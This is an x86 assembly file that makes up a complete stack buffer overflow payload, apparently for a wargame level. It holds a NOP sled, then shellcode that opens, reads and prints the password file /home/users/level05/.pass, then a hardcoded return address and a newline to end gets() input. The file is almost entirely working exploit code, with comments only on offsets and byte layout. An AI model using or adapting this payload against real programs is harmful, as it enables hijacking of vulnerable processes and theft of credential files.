.intel_syntax noprefix
.text
.global _start

_start:
    # ==================================================
    # 1. THE NOP SLED
    # ==================================================
    # We use .fill to repeat the \x90 byte automatically.
    # Total offset = 156. The shellcode below is exactly 49 bytes.
    # 156 - 49 = 107 NOPs needed.
    .fill 107, 1, 0x90

    # ==================================================
    # 2. THE SHELLCODE (49 bytes)
    # ==================================================
    xor eax, eax            
    push eax                
    
    push 0x73736170        # "pass"
    push 0x2e2f3530        # "05/." (Updated to 5)
    push 0x6c657665        # "evel"
    push 0x6c2f7372        # "rs/l"
    push 0x6573752f        # "/use"
    push 0x656d6f68        # "home"
    push 0x2f2f2f2f        # "////"

    mov ebx, esp            

    xor ecx, ecx            
    xor edx, edx            
    mov al, 5               
    int 0x80                

    mov ebx, eax            
    sub esp, 64             
    mov ecx, esp            
    xor edx, edx
    mov dl, 64              
    xor eax, eax
    mov al, 3               
    int 0x80                

    mov edx, eax            
    xor ebx, ebx
    mov bl, 1               
    xor eax, eax
    mov al, 4               
    int 0x80                

    xor ebx, ebx            
    xor eax, eax
    mov al, 1               
    int 0x80                

    # ==================================================
    # 3. THE RETURN ADDRESS & NEWLINE
    # ==================================================
    # Target address: 0xffffdda8 / 0xffffdda0 is the very START
    # We emit the raw bytes directly in Little Endian order.
    .byte 0xa8, 0xdd, 0xff, 0xff
    
    # \n (0x0a) to signal the end of input for gets()
    .byte 0x0a